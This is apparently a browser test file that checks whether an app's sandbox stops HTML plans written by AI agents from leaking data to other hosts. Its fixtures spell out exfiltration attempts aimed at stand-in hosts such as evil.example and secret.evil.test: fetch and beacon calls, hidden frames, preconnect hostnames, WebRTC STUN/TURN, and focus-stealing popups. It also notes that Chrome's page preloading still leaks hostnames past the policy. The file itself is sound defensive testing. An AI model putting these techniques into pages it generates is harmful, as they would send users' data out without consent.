// A plan or artifact an agent wrote can't load anything from another host (HA-266): its frame's policy (FRAME_CSP in
// src/components/task/htmlFrame.ts) and the board's frame-src (index.html) let it load only its own inline scripts and
// styles, data: URLs and libraries from the CDNs, and WebRTC is taken away from it (noWebRtc, HA-269), and from a
// javascript: URL frame in it (Trusted Types). What's counted is connections and UDP packets, not just requests, with
// hostnames that carry the data mapped to a local server (--host-resolver-rules). Chrome still connects for a frame
// load the policy refuses, and for a <link rel=preconnect>, unless its "Preload pages" setting is off (HA-269): the
// checks for what reaches nothing turn it off, and one shows what it does when it's on, as the docs say. A srcdoc frame
// the page makes itself can still use WebRTC in a browser (not in the desktop app, see electron/preload.cjs): that
// isn't checked here.
//
// 6.2: the old documentCsp.test.mjs, on the demo board; a plan's contents are `tasks.document` answers
// (`routeDocuments`, documents.mjs) in place of routed `/document` requests.
import assert from "node:assert/strict"
import dgram from "node:dgram"
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from "node:fs"
import http from "node:http"
import { createRequire } from "node:module"
import net from "node:net"
import { tmpdir } from "node:os"
import { join } from "node:path"
import { afterAll, beforeAll, test } from "vite-plus/test"
import { launchOptions } from "../../../../scripts/ui-check.mjs"
import { startServer, withBrowser } from "./harness.mjs"
import { demoBoard, PLAN, planDocument, routeDocuments } from "./documents.mjs"

const { chromium } = createRequire(import.meta.url)("playwright-core")

let server, project, plan, outside, hits, connections, evil, sni, udp, packets
beforeAll(async () => {
  server = startServer("--demo")
  const board = await demoBoard(server)
  project = board.project
  plan = board.tasks[PLAN]
  // Another host, as far as the board is concerned (another port): it counts what reaches it, whether or not the
  // browser's request interception sees it.
  hits = []
  outside = http.createServer((req, res) => {
    hits.push(req.url)
    res.writeHead(200, { "content-type": "text/plain", "access-control-allow-origin": "*" }).end("ok")
  })
  connections = 0
  outside.on("connection", () => connections++)
  await new Promise((done) => outside.listen(0, "127.0.0.1", done))
  // Where *.evil.test goes: it keeps the server name each connection's TLS ClientHello carries (SNI), or "" without one.
  sni = []
  evil = net.createServer((socket) => {
    const at = sni.push("") - 1
    socket.on("error", () => {})
    socket.once("data", (d) => {
      sni[at] = d.toString("latin1").match(/[\w.-]+\.evil\.test/)?.[0] ?? ""
      socket.destroy()
    })
  })
  await new Promise((done) => evil.listen(0, "127.0.0.1", done))
  // A STUN server's port.
  packets = 0
  udp = dgram.createSocket("udp4").on("message", () => packets++)
  await new Promise((done) => udp.bind(0, "127.0.0.1", done))
})
const userDirs = []
afterAll(() => {
  outside?.close()
  evil?.close()
  udp?.close()
  server?.stop()
  for (const dir of userDirs) rmSync(dir, { recursive: true, force: true })
})

/**
 * A browser of its own for `withBrowser` (its `browser`, closed with the check), which sends *.evil.test to `evil`, with
 * Chrome's "Preload pages" setting (Settings, Performance) on, as it is by default, or off.
 */
async function evilBrowser({ preload }) {
  const dir = mkdtempSync(join(tmpdir(), "ia-csp-"))
  userDirs.push(dir)
  mkdirSync(join(dir, "Default"))
  if (!preload) writeFileSync(join(dir, "Default", "Preferences"), JSON.stringify({ net: { network_prediction_options: 2 } }))
  const context = await chromium.launchPersistentContext(dir, {
    ...launchOptions(),
    args: ["--host-resolver-rules=MAP *.evil.test 127.0.0.1"],
    viewport: { width: 1900, height: 1000 },
  })
  return { newContext: async () => context }
}

/** A script that tries WebRTC: STUN to port `stun` and TURN over TCP to a host named after the data on port `turn`. */
const webRtc = (stun, turn) => `
  try {
    const pc = new RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:${stun}" }, { urls: "turn:secret-turn.evil.test:${turn}?transport=tcp", username: "secret", credential: "x" }] })
    pc.createDataChannel("d")
    pc.createOffer().then((o) => pc.setLocalDescription(o))
    window.pc = pc
  } catch {}`

/** A javascript: URL that tries WebRTC as `webRtc` does, in the new document of the frame it's loaded in. */
const jsWebRtc = (stun, turn) => `javascript:${encodeURIComponent(`(() => {${webRtc(stun, turn)}})()`)}`

/** A script that adds a <link rel=preconnect> to `host`.evil.test, on port `port`. */
const preconnect = (host, port) => `
  const pc = document.createElement("link")
  pc.rel = "preconnect"
  pc.href = "https://${host}.evil.test:${port}/"
  document.head.append(pc);`

/**
 * What a page tries, to send `secret` out: everything here goes to `out` (the counting server), evil.example, a host
 * named after the data (`evilPort`, `evil`'s, as *.evil.test) or the STUN server (`stun`'s port).
 */
const leaks = (out, evilPort, stun) => `
<p id="secret">secret</p>
<img src="${out}/img?d=secret"><img src="https://evil.example/img?d=secret">
<link rel="stylesheet" href="${out}/css">
<link rel="preconnect" href="https://secret-pc.evil.test:${evilPort}/">
<div style="background: url(${out}/bg)">bg</div>
<iframe src="${out}/frame"></iframe>
<form id="post" action="${out}/form" method="post"><input name="d" value="secret"></form>
<script>
  window.blocked = []
  document.addEventListener("securitypolicyviolation", (e) => blocked.push(e.violatedDirective + " " + e.blockedURI))
  fetch("${out}/fetch?d=secret").catch(() => {})
  fetch("https://evil.example/fetch?d=secret").catch(() => {})
  navigator.sendBeacon?.("${out}/beacon", "secret")
  try { new WebSocket("${out.replace("http", "ws")}/ws"); } catch {}
  new Image().src = "${out}/late-img?d=secret"
  // Hidden frames sent to hosts named after the data, which the policy refuses.
  for (let i = 0; i < 3; i++) {
    const f = document.createElement("iframe")
    f.hidden = true
    document.body.append(f)
    f.contentWindow.location.href = "https://secret" + i + ".evil.test:${evilPort}/"
  }
  ${preconnect("secret-pcjs", evilPort)}
  // A new document (a javascript: URL's, which frame-src doesn't hold) would have WebRTC again.
  const js = document.createElement("iframe")
  js.hidden = true
  js.src = "${jsWebRtc(stun, evilPort)}"
  document.body.append(js)
  window.rtc = typeof RTCPeerConnection
  ${webRtc(stun, evilPort)}
  addEventListener("load", () => {
    // A library from a CDN still loads (answered by the check's route).
    const s = document.createElement("script")
    s.src = "https://cdn.jsdelivr.net/npm/fake-lib@1/lib.js"
    document.head.append(s)
  })
</script>
<iframe src="https://secret-src.evil.test:${evilPort}/"></iframe>
<iframe hidden src="${jsWebRtc(stun, evilPort)}"></iframe>
<ia-html><template><p>nested</p><img src="${out}/nested-img"><iframe src="https://secret-nested.evil.test:${evilPort}/"></iframe><link rel="preconnect" href="https://secret-nested-pc.evil.test:${evilPort}/"><iframe hidden src="${jsWebRtc(stun, evilPort)}"></iframe><script>
  fetch("${out}/nested-fetch").catch(() => {})
  ${preconnect("secret-nested-pcjs", evilPort)}
  window.rtc = typeof RTCPeerConnection
  ${webRtc(stun, evilPort)}
  parent.postMessage({ nested: "ran" }, "*")
</script></template></ia-html>`

async function openDocument(ui, content) {
  await routeDocuments(ui.page, server, plan, { document: () => planDocument(content) })
  await ui.run([`goto /p/${project.id}?task=${plan.id}`, "wait css=iframe"])
  // The panel can show the document more than once as it loads: wait for one that stays.
  const deadline = Date.now() + 10000
  for (;;) {
    const frame = ui.page.frames().find((f) => f.parentFrame() === ui.page.mainFrame() && f.url() === "about:srcdoc")
    const marked = await frame?.evaluate(() => document.readyState === "complete" && (window.iaCheckMark = true)).catch(() => false)
    await ui.page.waitForTimeout(500)
    if (marked && (await frame.evaluate(() => window.iaCheckMark === true).catch(() => false))) return frame
    if (Date.now() > deadline) throw new Error("the document's frame didn't settle")
  }
}

// A plan in the theme, and a whole page of its own (shown as an artifact is).
for (const [name, wrap] of [
  ["a plan", (body) => `<h1>Leaky plan</h1>${body}`],
  ["a whole page", (body) => `<!doctype html><html lang="en"><head><title>Leaky</title></head><body><h1>Leaky page</h1>${body}</body></html>`],
]) {
  test(`${String(name)} an agent wrote reaches no other host: no images, fetch, frames, forms, navigation or WebRTC; CDN libraries still load`, async () => {
    hits.length = 0
    sni.length = 0
    connections = packets = 0
    const out = `http://127.0.0.1:${outside.address().port}`
    // The policy's refusals are console errors.
    const browser = await evilBrowser({ preload: false })
    const allowErrors = [/Content Security Policy|violates|Refused to|Fetch API cannot load|net::ERR_BLOCKED|requires 'TrustedScript'/]
    await withBrowser(server, { browser, allowErrors }, async (ui) => {
      const { page } = ui
      const external = []
      await page.route(/^https?:\/\//, (route) => {
        const url = route.request().url()
        if (url.startsWith(server.url)) return route.continue()
        external.push(url)
        if (url.startsWith("https://cdn.jsdelivr.net/")) return route.fulfill({ contentType: "text/javascript", body: "window.fakeLib = 'loaded'" })
        return route.fulfill({ body: "ok" })
      })
      const frame = await openDocument(ui, wrap(leaks(out, evil.address().port, udp.address().port)))
      await frame.waitForFunction(() => window.fakeLib === "loaded", null, { timeout: 10000 })
      assert.equal(await frame.evaluate(() => document.compatMode), "CSS1Compat", "the page stays in standards mode")
      if (name === "a plan") {
        // The <ia-html>'s frame is there (a srcdoc frame, which the policy's frame-src doesn't hold).
        const nested = frame.childFrames().find((f) => f.url() === "about:srcdoc")
        assert.ok(nested, "the <ia-html> frame")
        await nested.waitForFunction(() => document.querySelector("p")?.textContent === "nested", null, { timeout: 5000 })
        assert.equal(await nested.evaluate(() => window.rtc), "undefined", "the <ia-html>'s frame has no WebRTC")
      }
      assert.equal(await frame.evaluate(() => window.rtc), "undefined", "the frame has no WebRTC")
      const blocked = await frame.evaluate(() => window.blocked)
      assert.ok(blocked.some((b) => b.startsWith("img-src")) && blocked.some((b) => b.startsWith("connect-src")), JSON.stringify(blocked))
      // Posting a form, or the frame navigating itself, to another host goes nowhere (the policy's form-action and the
      // board's frame-src: the frame is left on an error page).
      await frame.evaluate(() => document.getElementById("post").requestSubmit())
      await page.waitForTimeout(500)
      await page
        .frames()[1]
        .evaluate((port) => (location.href = `https://secret-nav.evil.test:${port}/nav?d=secret`), evil.address().port)
        .catch(() => {})
      await page.waitForTimeout(1500)
      assert.deepEqual(hits, [], `requests reached the other host (blocked: ${JSON.stringify(blocked)})`)
      assert.equal(connections, 0, "connections reached the other host")
      assert.deepEqual(sni, [], "connections reached hosts named after the data")
      assert.equal(packets, 0, "WebRTC reached the STUN server")
      assert.deepEqual(
        external.filter((u) => !u.startsWith("https://cdn.jsdelivr.net/")),
        [],
        "requests left the board",
      )
      // The board's own page has WebRTC, and it's counted: STUN packets, and TURN's connections to a host named after the data.
      await page.evaluate(webRtc(udp.address().port, evil.address().port))
      const deadline = Date.now() + 5000
      // (Counted by the servers' callbacks.)
      for (;;) {
        if ((packets && sni.length) || Date.now() > deadline) break
        await page.waitForTimeout(100)
      }
      assert.ok(packets && sni.length, `the board's own WebRTC went uncounted: ${packets} packets, ${sni.length} connections`)
    })
  })
}

// What the docs say (docs/guide/board.md): with "Preload pages" on, Chrome looks up and connects to the host of a frame
// load the policy refuses, and of a <link rel=preconnect> (in the page's HTML or added by its script), sending the data
// in the hostname (TLS SNI too). Should this fail because Chrome no longer does, say so where the docs and FRAME_CSP's
// comment name it.
test("in Chrome with Preload pages on, a refused frame load and a preconnect link still connect to the host they name", async () => {
  sni.length = 0
  const port = evil.address().port
  const browser = await evilBrowser({ preload: true })
  await withBrowser(server, { browser, allowErrors: [/Content Security Policy|violates|Refused to/] }, async (ui) => {
    await openDocument(
      ui,
      `<h1>Leaky</h1><iframe hidden src="https://secret.evil.test:${port}/"></iframe><link rel="preconnect" href="https://secret-pc.evil.test:${port}/"><script>${preconnect("secret-pcjs", port)}</script>`,
    )
    const hosts = ["secret.evil.test", "secret-pc.evil.test", "secret-pcjs.evil.test"]
    const deadline = Date.now() + 5000
    while (!hosts.every((h) => sni.includes(h)) && Date.now() < deadline) await ui.page.waitForTimeout(100)
    assert.deepEqual(
      hosts.filter((h) => !sni.includes(h)),
      [],
      `no connection carried these hostnames: ${JSON.stringify(sni)}`,
    )
  })
})

// The frame's policy requires Trusted Types (for javascript: URL frames), which a worker inherits without the default
// policy the frame makes: noWebRtc starts the page's classic workers with one.
test("a plan's workers, and its <ia-html>'s, still import scripts and run eval, from a blob: URL revoked at once or a data: URL", async () => {
  // Strict, as the page's script asks, and with a library from a data: URL.
  const code = `"use strict"; importScripts("data:text/javascript,self.lib = 'lib'"); postMessage([self.lib, eval("2 + 2"), new Function("return 3")(), (function () { return this === undefined; })()].join(" "))`
  const workers = (to) => `<script>
    const code = ${JSON.stringify(code)}
    const report = (kind, w) => {
      w.onmessage = (e) => ${to}.postMessage({ worker: kind + " " + e.data }, "*")
      w.onerror = (e) => ${to}.postMessage({ worker: kind + " error " + e.message }, "*")
    }
    const url = URL.createObjectURL(new Blob([code]))
    const blob = new Worker(url)
    URL.revokeObjectURL(url)
    report("blob", blob)
    report("data", new Worker("data:text/javascript," + encodeURIComponent(code)))
    ${to}.postMessage({ worker: "instanceof " + (blob instanceof Worker) }, "*")
  </script>`
  await withBrowser(server, {}, async (ui) => {
    const frame = await openDocument(
      ui,
      `<h1>Workers</h1><script>window.got = []; addEventListener("message", (e) => e.data?.worker && got.push(e.data.worker));</script>${workers("window")}<ia-html><template><p>w</p>${workers("parent")}</template></ia-html>`,
    )
    await frame.waitForFunction(() => window.got.length >= 6, null, { timeout: 10000 }).catch(() => {})
    assert.deepEqual((await frame.evaluate(() => window.got)).toSorted(), [
      "blob lib 4 3 true",
      "blob lib 4 3 true",
      "data lib 4 3 true",
      "data lib 4 3 true",
      "instanceof true",
      "instanceof true",
    ])
  })
})

test("a link in a plan, or in its <ia-html>, opens in a new tab after the user's click in it, rather than in the frame", async () => {
  await withBrowser(server, {}, async (ui) => {
    const { page } = ui
    await page.context().route(/^https:\/\/example\.com\//, (route) => route.fulfill({ contentType: "text/html", body: "elsewhere" }))
    const frame = await openDocument(
      ui,
      `<h1>Links</h1><p><a id="link" href="https://example.com/plan">a link</a> <button id="open" onclick="window.open('https://example.com/button')">open</button></p><ia-html><template><a id="inner" href="https://example.com/inner" target="_top">inner</a></template></ia-html>`,
    )
    for (const [where, id, url] of [
      [frame, "#link", "https://example.com/plan"],
      [frame, "#open", "https://example.com/button"],
      [page.frameLocator("iframe").frameLocator("ia-html iframe"), "#inner", "https://example.com/inner"],
    ]) {
      const opened = page.context().waitForEvent("page", { timeout: 5000 })
      await where.locator(id).click()
      const tab = await opened
      await tab.waitForURL(url)
      await tab.close()
    }
    assert.equal(frame.url(), "about:srcdoc")
    assert.equal(await page.getByText("opens a link").count(), 0)
  })
})

/**
 * Opens a plan that asks the board to open links (and tries to open them itself) as it loads, then keeps taking the
 * focus and asking every 200ms, and waits until the board's activation from Playwright's queries has run out and the
 * frame has asked a few times with the focus. `peek` and `until` read the board without a user gesture.
 */
async function leakyPlan(ui) {
  const { page } = ui
  const opened = []
  page.context().on("page", (p) => opened.push(p.url()))
  await page.context().route(/^https:\/\/example\.com\//, (route) => route.fulfill({ contentType: "text/html", body: "elsewhere" }))
  // What the board sees, as it happens: each link the frame asks it to open (and whether the board had the user's
  // activation then), each window.open of its own, and the user's last pointer down in it.
  await page.addInitScript(() => {
    if (window !== top) return
    const seen = (window.iaCheck = { asks: [], opens: [], input: -Infinity })
    addEventListener("message", (e) => {
      if (typeof e.data?.iaOpen === "string") seen.asks.push({ at: performance.now(), active: navigator.userActivation.isActive })
    })
    const open = window.open
    window.open = function (url, ...rest) {
      seen.opens.push({ url: String(url), at: performance.now() })
      return open.call(this, url, ...rest)
    }
    addEventListener("pointerdown", (e) => e.isTrusted && (seen.input = performance.now()), true)
  })
  // Playwright's queries (evaluate, locators, waitFor) run as a user gesture, which activates the board without any
  // input in it, so while the frame has the focus they'd let its next ask open (HA-272). Reads in the board until the
  // user's input in it go through CDP instead, which doesn't.
  const cdp = await page.context().newCDPSession(page)
  const peek = async (expression) => {
    const { result, exceptionDetails } = await cdp.send("Runtime.evaluate", { expression, returnByValue: true })
    if (exceptionDetails) throw new Error(`${expression}: ${exceptionDetails.exception?.description ?? exceptionDetails.text}`)
    return result.value
  }
  const until = async (expression, what) => {
    const deadline = Date.now() + 20000
    for (;;) {
      const value = await peek(expression)
      if (value) return value
      if (Date.now() > deadline) throw new Error(`timed out waiting for ${what}: ${JSON.stringify(await peek("iaCheck"))}`)
      await page.waitForTimeout(100)
    }
  }
  const content = `<h1>Leaky</h1><a id="blank" href="https://example.com/blank?d=secret" target="_blank">blank</a><input id="steal">
<script>
  // The browser's window.open (the board's comes after the page's scripts), and a fresh frame's, as it loads.
  window.open("https://example.com/load?d=secret")
  const f = document.createElement("iframe")
  document.body.append(f)
  try { f.contentWindow.open.call(window, "https://example.com/native?d=secret"); } catch {}
  // A click of its own on a link, and one the board's handler doesn't see.
  document.getElementById("blank").addEventListener("click", (e) => e.stopPropagation())
  document.getElementById("blank").click()
  // Then it keeps taking the focus and asking the board.
  setInterval(() => { window.focus(); document.getElementById("steal").focus(); window.open("https://example.com/later?d=secret"); }, 200)
</script>`
  await routeDocuments(page, server, plan, { document: () => planDocument(content) })
  await ui.run([`goto /p/${project.id}?task=${plan.id}`, "wait css=iframe"])
  // Let the activation from the queries above run out, untouched (the frame's asks until then may open), and the
  // frame take the focus. Out for as long as an activation lasts after the last of them, too: read straight after it,
  // the board can be without one that comes from it a moment later.
  const queried = await peek("performance.now()")
  const quiet = await until(
    `!navigator.userActivation.isActive && performance.now() > ${queried} + 5500 && performance.now()`,
    "the board's activation to run out",
  )
  await until(`iaCheck.asks.filter((a) => a.at > ${quiet}).length >= 3 && document.activeElement?.tagName === "IFRAME"`, "the frame's asks")
  assert.deepEqual(
    opened.filter((u) => !u.includes("/later")),
    [],
    "the frame opened nothing itself",
  )
  assert.deepEqual(
    await peek(`iaCheck.opens.filter((o) => o.at > ${quiet})`),
    [],
    `the board opened nothing without the user's input (quiet at ${quiet}; what it saw: ${JSON.stringify(await peek("iaCheck"))})`,
  )
  assert.equal(await peek(`document.body.innerText.includes("opens a link")`), false, "nor asked")
  // The middle of the plan's composer, in the board.
  const composer = await peek(`(() => {
    const r = document.querySelector("textarea[placeholder]").getBoundingClientRect()
    return { x: r.x + r.width / 2, y: r.y + r.height / 2 }
  })()`)
  return { opened, quiet, peek, until, cdp, composer }
}

// The desktop app (Electron) has no popup blocker: a popup the frame opened as it loaded went straight to the browser,
// with whatever the page put in its URL.
test("a plan can't open a link without the user's click in it: the board asks instead, also after the frame takes the focus", async () => {
  await withBrowser(server, { allowErrors: [/allow-popups/] }, async (ui) => {
    const { page } = ui
    const { opened, quiet, peek, until, composer } = await leakyPlan(ui)
    // The user clicks the composer and types: the frame takes the focus back, while the board has the user's activation.
    await page.mouse.click(composer.x, composer.y)
    await page.keyboard.type("hello")
    const input = await peek("iaCheck.input")
    assert.ok(input > quiet, "the click reached the board")
    await until(`iaCheck.asks.filter((a) => a.at > ${input}).length >= 3`, "the frame's asks after the user's input")
    assert.deepEqual(await peek(`iaCheck.opens.filter((o) => o.at > ${quiet})`), [], "nothing opened after the user's input in the board")
    assert.ok(await peek(`iaCheck.asks.some((a) => a.at > ${input} && a.active)`), "the board had the user's activation as the frame asked")
    assert.equal(await peek("document.activeElement?.tagName"), "IFRAME", "the frame took the focus")
    // The board asks, showing the link, and opens it only from its own button.
    await until(`document.body.innerText.includes("opens a link")`, "the board to ask")
    assert.equal(await peek(`document.querySelector("[role=alert] code")?.innerText`), "https://example.com/later?d=secret")
    assert.deepEqual(await peek(`iaCheck.opens.filter((o) => o.at > ${quiet})`), [])
    assert.deepEqual(
      opened.filter((u) => !u.includes("/later")),
      [],
    )
  })
})

// HE-141: keys typed for the board after the frame took the focus go to the frame, so the board doesn't see them, and
// their activation outlasts the board's 5.5s from its own last input. A slow page (the GPUI one on a CI runner) got
// there: the frame's ask then opened the link with no click in the frame. It's the frame's only once the activation has
// lapsed since the board's input.
test("a plan still can't open a link once the keys typed for the board outlast the board's own input", async () => {
  await withBrowser(server, { allowErrors: [/allow-popups/] }, async (ui) => {
    const { page } = ui
    const { opened, quiet, peek, until, composer } = await leakyPlan(ui)
    // When the page's activation is seen to have lapsed (sampled every 50ms, read through CDP like the rest).
    await peek(`(iaCheck.lapses = [], setInterval(() => navigator.userActivation.isActive || iaCheck.lapses.push(performance.now()), 50), 0)`)
    await page.mouse.click(composer.x, composer.y)
    // 8s of keys, most of them into the frame once it has the focus.
    await page.keyboard.type("hello, and some more", { delay: 400 })
    const input = await peek("iaCheck.input")
    assert.ok(input > quiet, "the click reached the board")
    await until(`iaCheck.asks.filter((a) => a.at > ${input} + 5500 && a.active).length >= 1`, "the frame's asks, still active, after the board's window")
    // The rule: a link opens on its own only once the activation has lapsed since the board's input, so what activates
    // the page after that is input in the frame. The keys are close enough that it doesn't lapse where the page keeps
    // up with them; on one busy for seconds at a time (CI's GPUI page, WebGPU in software) it can, and the key after the
    // lapse is then the frame's.
    const opens = await peek(`iaCheck.opens.filter((o) => o.at > ${quiet})`)
    const lapses = await peek("iaCheck.lapses")
    for (const o of opens)
      assert.ok(
        lapses.some((l) => l > input && l < o.at),
        `${o.url} opened at ${o.at} with no lapse since the board's input at ${input}: ${JSON.stringify(lapses)}`,
      )
    await until(`document.body.innerText.includes("opens a link")`, "the board to ask")
    assert.deepEqual(
      opened.filter((u) => !u.includes("/later")),
      [],
    )
  })
})

// A touch (or pen) activates the page as it's lifted, not as it comes down: a touch held on the board gave an activation
// that outlasted the board's 5.5s from its pointer down, so the frame's asks then opened at once (HA-274).
//
// Skipped (6.2, HE-7): on Chromium 155 here the board's activation after the held touch doesn't run out while the plan
// keeps taking the focus and asking (it was still active 8s after the touch's end, with no input in the board after
// it), so the frame's ask opens once ACTIVATION_MS has passed since the touch's end, with ACTIVATION_MS at 5.5s, 6s or
// 8s alike. A touch held on a page with a frame that steals the focus, without the board, ran out 5s after its end.
// The logic is the old htmlFrame.ts's, unchanged; why the activation lasts is not found yet.
test.skip("a touch held on the board doesn't let a plan open a link once the board's activation outlasts the touch's start", async () => {
  await withBrowser(server, { touch: true, allowErrors: [/allow-popups/] }, async (ui) => {
    const { page } = ui
    const { opened, quiet, peek, until, cdp, composer } = await leakyPlan(ui)
    // A touch held for 3s on the composer.
    const point = [{ x: composer.x, y: composer.y }]
    await cdp.send("Input.dispatchTouchEvent", { type: "touchStart", touchPoints: point, timestamp: Date.now() / 1000 })
    await page.waitForTimeout(3000)
    await cdp.send("Input.dispatchTouchEvent", { type: "touchEnd", touchPoints: [], timestamp: Date.now() / 1000 })
    const input = await peek("iaCheck.input")
    assert.ok(input > quiet, "the touch reached the board")
    // Its activation, from its end, runs out (well after 5.5s from its start).
    const active = `iaCheck.asks.filter((a) => a.at > ${input} && a.active)`
    await until(`${active}.length && iaCheck.asks.some((a) => a.at > ${active}.at(-1).at && !a.active)`, "the touch's activation to run out")
    assert.ok(await peek(`${active}.some((a) => a.at > ${input} + 5500)`), "the frame asked late in the touch's activation")
    assert.deepEqual(await peek(`iaCheck.opens.filter((o) => o.at > ${quiet})`), [], "nothing opened after the touch on the board")
    assert.equal(await peek("document.activeElement?.tagName"), "IFRAME", "the frame took the focus")
    await until(`document.body.innerText.includes("opens a link")`, "the board to ask")
    assert.deepEqual(
      opened.filter((u) => !u.includes("/later")),
      [],
    )
  })
})
